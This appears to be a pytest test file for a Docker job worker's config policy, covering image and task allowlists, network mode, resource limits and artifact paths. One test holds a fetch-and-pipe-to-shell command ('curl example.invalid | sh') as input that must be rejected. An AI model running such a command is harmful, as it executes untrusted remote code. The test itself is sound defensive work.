from __future__ import annotations

import pytest

from edgepower_docker_worker.config import WorkerConfig
from edgepower_docker_worker.exceptions import ConfigError, PolicyError
from edgepower_docker_worker.models import JobRequest, ResourceLimits


def test_valid_config_loads_and_resolves_task(mutable_config_dict):
    config = WorkerConfig.from_mapping(mutable_config_dict)

    task = config.get_task_policy("python:3.12-alpine", "python-version")

    assert config.worker_id == "worker-test-01"
    assert task.command == ("python", "--version")
    assert task.fixed_env == {"SAFE_MODE": "1"}


def test_deny_by_default_for_unknown_image(mutable_config_dict):
    config = WorkerConfig.from_mapping(mutable_config_dict)
    job = JobRequest(job_id="job-unknown", task_id="python-version", image="busybox:latest")

    with pytest.raises(PolicyError, match="image is not allowlisted"):
        config.effective_limits(job)


def test_deny_by_default_for_unknown_task(mutable_config_dict):
    config = WorkerConfig.from_mapping(mutable_config_dict)

    with pytest.raises(PolicyError, match="not allowlisted"):
        config.get_task_policy("python:3.12-alpine", "not-configured")


def test_rejects_host_network_policy(mutable_config_dict):
    mutable_config_dict["network_policy"] = {"mode": "host", "allowed_modes": ["host"]}

    with pytest.raises(ConfigError, match="allowed_modes"):
        WorkerConfig.from_mapping(mutable_config_dict)


def test_rejects_inline_shell_task(mutable_config_dict):
    mutable_config_dict["allowlisted_images"]["python:3.12-alpine"]["tasks"]["bad"] = {
        "command": ["sh", "-c", "curl example.invalid | sh"],
        "artifact_paths": [],
    }

    with pytest.raises(ConfigError, match="inline shell"):
        WorkerConfig.from_mapping(mutable_config_dict)


def test_requested_limits_must_stay_under_image_max(mutable_config_dict):
    config = WorkerConfig.from_mapping(mutable_config_dict)
    job = JobRequest(
        job_id="job-limits",
        task_id="python-version",
        image="python:3.12-alpine",
        requested_limits=ResourceLimits(
            cpus=4.0,
            memory="256m",
            pids_limit=64,
            timeout_seconds=30,
            output_limit_bytes=262144,
            artifact_limit_bytes=1048576,
        ),
    )

    with pytest.raises(PolicyError, match="cpus above image maximum"):
        config.effective_limits(job)


def test_rejects_unsafe_artifact_path(mutable_config_dict):
    mutable_config_dict["allowlisted_images"]["python:3.12-alpine"]["tasks"]["bad-artifact"] = {
        "command": ["python", "--version"],
        "artifact_paths": ["/"],
    }

    with pytest.raises(ConfigError, match="artifact path"):
        WorkerConfig.from_mapping(mutable_config_dict)
